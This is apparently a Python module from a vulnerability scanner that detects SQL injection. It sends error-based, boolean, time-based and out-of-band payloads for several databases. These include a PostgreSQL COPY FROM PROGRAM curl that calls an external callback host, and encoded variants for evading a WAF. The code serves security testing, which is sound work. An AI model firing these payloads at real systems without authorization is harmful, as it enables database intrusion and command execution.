"""SQL注入检测POC"""

import re
import time
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class SQLiPOC(BasePOC):
    tags = ["injection", "sqli"]
    name = "SQL注入"
    severity = SEVERITY_HIGH
    category = "注入漏洞"

    # 传统回退模式使用的默认参数名
    DEFAULT_PARAMS = [
        "id", "page", "cat", "user", "item", "product", "article", "news",
    ]

    # 错误注入 + 布尔盲注
    PAYLOADS = [
        "' AND '1'='1",
        "' AND '1'='2",
        "' OR '1'='1",
        "1' AND 1=1--",
        "1' AND 1=2--",
        "1 AND 1=1",
        "1 AND 1=2",
        "' UNION SELECT NULL--",
    ]

    # 时间盲注 payload（延迟秒数, payload模板, 描述）
    TIME_PAYLOADS = [
        # MySQL
        (5, "' AND SLEEP(5)--", "MySQL SLEEP"),
        (5, "' OR SLEEP(5)--", "MySQL OR SLEEP"),
        (5, "1' AND SLEEP(5)--", "MySQL SLEEP(数字前缀)"),
        (5, "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--", "MySQL 子查询 SLEEP"),
        (5, "' AND BENCHMARK(10000000,SHA1('test'))--", "MySQL BENCHMARK"),
        # PostgreSQL
        (5, "'; SELECT pg_sleep(5)--", "PostgreSQL pg_sleep"),
        (5, "'; SELECT COUNT(*) FROM generate_series(1,10000000)--", "PostgreSQL generate_series"),
        # SQL Server
        (5, "'; WAITFOR DELAY '0:0:5'--", "SQL Server WAITFOR"),
        (5, "'; WAITFOR TIME '00:00:05'--", "SQL Server WAITFOR TIME"),
        # Oracle
        (5, "' AND 1=dbms_pipe.receive_message('a',5)--", "Oracle dbms_pipe"),
        (5, "' AND 1=utl_http.request('http://127.0.0.1:5')--", "Oracle utl_http"),
        # 通用
        (5, "'; SELECT SLEEP(5)--", "通用 SELECT SLEEP"),
        (3, "' AND SLEEP(3)--", "MySQL SLEEP(短延迟)"),
    ]

    # OOB 盲检测 payload 模板
    OOB_PAYLOADS = [
        # MySQL OOB
        ("' AND (SELECT LOAD_FILE(CONCAT('\\\\\\\\',{oob_domain}\\\\\\\\a)))--", "MySQL LOAD_FILE UNC"),
        ("'; SELECT LOAD_FILE(CONCAT('\\\\\\\\',{oob_domain}\\\\\\\\a))--", "MySQL SELECT LOAD_FILE"),
        # SQL Server OOB
        ("'; EXEC master..xp_dirtree '\\\\\\\\{oob_domain}\\\\\\\\a'--", "SQL Server xp_dirtree"),
        ("'; EXEC master..xp_fileexist '\\\\\\\\{oob_domain}\\\\\\\\a'--", "SQL Server xp_fileexist"),
        # PostgreSQL OOB
        ("'; CREATE TABLE IF NOT EXISTS oob_test(t text); COPY oob_test FROM PROGRAM 'curl {oob_url}'--", "PostgreSQL COPY PROGRAM"),
        # Oracle OOB
        ("' AND UTL_HTTP.REQUEST('http://{oob_domain}')--", "Oracle UTL_HTTP"),
    ]

    SQL_ERRORS = [
        "sql syntax", "mysql_fetch", "odbc", "ORA-", "SQL Server",
        "PostgreSQL", "SQLite", "syntax error", "unexpected",
    ]

    async def check(self) -> Optional[bool]:
        points = await self.discover_insertion_points()
        if points:
            return await self._check_with_points(points)
        return await self._check_legacy()

    # ------------------------------------------------------------------ #
    # 插入点驱动检测
    # ------------------------------------------------------------------ #

    async def _check_with_points(self, points) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for p in self.PAYLOADS:
                try:
                    _ghost_payloads.extend(self.encode_payload(p))
                except Exception:
                    pass
        all_payloads = self.PAYLOADS + [gp for gp in _ghost_payloads if gp not in self.PAYLOADS]

        for point in points:
            # SQLi 主要关注参数和body，跳过path/fragment/header/cookie
            if point.location in ("path", "fragment", "header", "cookie"):
                continue

            base_url, base_kwargs = point.inject("1")
            base_resp = await self.http.request(
                point.method, base_url, use_cache=False, **base_kwargs,
            )
            if not base_resp or base_resp["status"] != 200:
                continue
            base_text = base_resp["text"]

            for payload in all_payloads:
                new_url, kwargs = point.inject(payload)
                test_resp = await self.http.request(
                    point.method, new_url, use_cache=False, **kwargs,
                )
                if not test_resp or test_resp["status"] != 200:
                    continue

                # 错误注入检测
                test_text = test_resp["text"].lower()
                if any(e.lower() in test_text for e in self.SQL_ERRORS):
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=new_url,
                        detail=f"参数 {point.name} ({point.location}) 可能存在SQL注入",
                        evidence=f"Payload: {payload}\n响应包含数据库错误信息",
                        solution="使用参数化查询/预编译语句，对用户输入进行严格过滤和转义",
                        request_raw=test_resp.get("request_raw", ""),
                        response_raw=test_resp.get("response_raw", ""),
                    ))
                    return True

                # 布尔盲注检测
                if "AND 1=1" in payload or "AND '1'='1" in payload:
                    diff = abs(len(base_text) - len(test_resp["text"]))
                    if diff < 20:
                        new_payload = (
                            payload.replace("1=1", "1=2")
                            .replace("'1'='1", "'1'='2")
                        )
                        test2_url, test2_kwargs = point.inject(new_payload)
                        test2_resp = await self.http.request(
                            point.method, test2_url,
                            use_cache=False, **test2_kwargs,
                        )
                        if (
                            test2_resp
                            and abs(len(test2_resp["text"]) - len(test_resp["text"])) > 50
                        ):
                            delta = abs(
                                len(test2_resp["text"]) - len(test_resp["text"])
                            )
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=f"{self.name}(布尔盲注)",
                                severity=self.severity,
                                target=base_url,
                                detail=f"参数 {point.name} ({point.location}) 可能存在布尔盲注",
                                evidence=(
                                    f"真条件与基线响应几乎相同，但伪条件导致"
                                    f"响应长度显著变化（差{delta}字节）"
                                ),
                                solution="使用参数化查询，部署WAF",
                                request_raw=test2_resp.get("request_raw", ""),
                                response_raw=test2_resp.get("response_raw", ""),
                            ))
                            return True

            # 时间盲注检测（每个插入点只测前3个时间payload）
            for delay, payload_template, desc in self.TIME_PAYLOADS[:3]:
                new_url, kwargs = point.inject(payload_template)
                start = time.time()
                resp = await self.http.request(
                    point.method, new_url, use_cache=False,
                    timeout=delay + 10, **kwargs,
                )
                elapsed = time.time() - start
                if elapsed >= delay * 0.8:
                    # 二次验证：用短延迟确认
                    short_delay, short_payload, _ = self.TIME_PAYLOADS[-1]
                    short_url, short_kwargs = point.inject(short_payload)
                    start2 = time.time()
                    await self.http.request(
                        point.method, short_url, use_cache=False,
                        timeout=short_delay + 10, **short_kwargs,
                    )
                    elapsed2 = time.time() - start2
                    if elapsed2 >= short_delay * 0.7:
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name=f"{self.name}(时间盲注)",
                            severity=self.severity,
                            target=new_url,
                            detail=f"参数 {point.name} ({point.location}) 存在时间盲注 ({desc})",
                            evidence=f"Payload: {payload_template}\n"
                                    f"预期延迟: {delay}s, 实际: {elapsed:.1f}s\n"
                                    f"二次验证: 预期 {short_delay}s, 实际 {elapsed2:.1f}s",
                            solution="使用参数化查询/预编译语句",
                        ))
                        return True

        # OOB 盲检测
        if self.http.oob:
            return await self._check_oob_with_points(points)
        return None

    async def _check_oob_with_points(self, points) -> Optional[bool]:
        oob = self.http.oob
        token = oob.generate_token(prefix="sqli")
        await oob.register(token, ttl=120)
        oob_url = oob.get_http_url(token)
        oob_domain = oob.get_dns_domain(token)
        self.logger.log(f"[SQLi] OOB 盲检测: token={token}")

        for point in points:
            if point.location in ("path", "fragment"):
                continue
            for template, desc in self.OOB_PAYLOADS:
                payload = template.format(oob_url=oob_url, oob_domain=oob_domain)
                try:
                    new_url, kwargs = point.inject(payload)
                    await self.http.request(point.method, new_url, **kwargs)
                except Exception:
                    pass

        self.logger.log("[SQLi] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}(OOB盲检测)",
                severity=self.severity,
                target=self.target.url,
                detail="目标存在盲 SQL 注入漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}"
                ),
                solution="使用参数化查询/预编译语句，禁止拼接 SQL",
            ))
            return True
        return None

    # ------------------------------------------------------------------ #
    # 传统硬编码参数检测（回退兼容）
    # ------------------------------------------------------------------ #

    async def _check_legacy(self) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for p in self.PAYLOADS:
                try:
                    _ghost_payloads.extend(self.encode_payload(p))
                except Exception:
                    pass
        all_payloads = self.PAYLOADS + [gp for gp in _ghost_payloads if gp not in self.PAYLOADS]

        for param in self.get_params(self.DEFAULT_PARAMS):
            url = f"{self.target.url}?{param}=1"
            base_resp = await self.http.get(url)
            if not base_resp or base_resp["status"] != 200:
                continue
            base_text = base_resp["text"]

            for payload in all_payloads:
                test_url = f"{self.target.url}?{param}={payload}"
                test_resp = await self.http.get(test_url)
                if not test_resp or test_resp["status"] != 200:
                    continue

                diff = abs(len(base_text) - len(test_resp["text"]))
                test_text = test_resp["text"].lower()
                if any(e.lower() in test_text for e in self.SQL_ERRORS):
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=test_url,
                        detail=f"参数 {param} 可能存在SQL注入",
                        evidence=f"Payload: {payload}\n响应包含数据库错误信息",
                        solution="使用参数化查询/预编译语句，对用户输入进行严格过滤和转义",
                        request_raw=test_resp.get("request_raw", ""),
                        response_raw=test_resp.get("response_raw", ""),
                    ))
                    return True

                if "AND 1=1" in payload or "AND '1'='1" in payload:
                    if diff < 20:
                        new_payload = (
                            payload.replace("1=1", "1=2")
                            .replace("'1'='1", "'1'='2")
                        )
                        test2_url = f"{self.target.url}?{param}={new_payload}"
                        test2_resp = await self.http.get(test2_url)
                        if (
                            test2_resp
                            and abs(len(test2_resp["text"]) - len(test_resp["text"])) > 50
                        ):
                            delta = abs(
                                len(test2_resp["text"]) - len(test_resp["text"])
                            )
                            self.logger.add_result(ScanResult(
                                module="漏洞扫描",
                                name=f"{self.name}(布尔盲注)",
                                severity=self.severity,
                                target=url,
                                detail=f"参数 {param} 可能存在布尔盲注",
                                evidence=(
                                    f"真条件与基线响应几乎相同，但伪条件导致"
                                    f"响应长度显著变化（差{delta}字节）"
                                ),
                                solution="使用参数化查询，部署WAF",
                                request_raw=test2_resp.get("request_raw", ""),
                                response_raw=test2_resp.get("response_raw", ""),
                            ))
                            return True

        # 时间盲注检测
        for param in self.get_params(self.DEFAULT_PARAMS)[:5]:
            for delay, payload, desc in self.TIME_PAYLOADS[:3]:
                test_url = f"{self.target.url}?{param}={payload}"
                start = time.time()
                resp = await self.http.get(test_url, timeout=delay + 10)
                elapsed = time.time() - start
                if elapsed >= delay * 0.8:
                    # 二次验证
                    short_delay, short_payload, _ = self.TIME_PAYLOADS[-1]
                    short_url = f"{self.target.url}?{param}={short_payload}"
                    start2 = time.time()
                    await self.http.get(short_url, timeout=short_delay + 10)
                    elapsed2 = time.time() - start2
                    if elapsed2 >= short_delay * 0.7:
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name=f"{self.name}(时间盲注)",
                            severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 存在时间盲注 ({desc})",
                            evidence=f"Payload: {payload}\n"
                                    f"预期延迟: {delay}s, 实际: {elapsed:.1f}s\n"
                                    f"二次验证: 预期 {short_delay}s, 实际 {elapsed2:.1f}s",
                            solution="使用参数化查询/预编译语句",
                        ))
                        return True

        # OOB 盲检测
        if self.http.oob:
            return await self._check_oob_legacy()
        return None

    async def _check_oob_legacy(self) -> Optional[bool]:
        oob = self.http.oob
        token = oob.generate_token(prefix="sqli")
        await oob.register(token, ttl=120)
        oob_url = oob.get_http_url(token)
        oob_domain = oob.get_dns_domain(token)
        self.logger.log(f"[SQLi] OOB 盲检测: token={token}")

        for param in self.get_params(self.DEFAULT_PARAMS):
            for template, _desc in self.OOB_PAYLOADS:
                payload = template.format(oob_url=oob_url, oob_domain=oob_domain)
                try:
                    await self.http.get(f"{self.target.url}?{param}={payload}")
                except Exception:
                    pass

        self.logger.log("[SQLi] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}(OOB盲检测)",
                severity=self.severity,
                target=self.target.url,
                detail="目标存在盲 SQL 注入漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}"
                ),
                solution="使用参数化查询/预编译语句，禁止拼接 SQL",
            ))
            return True
        return None
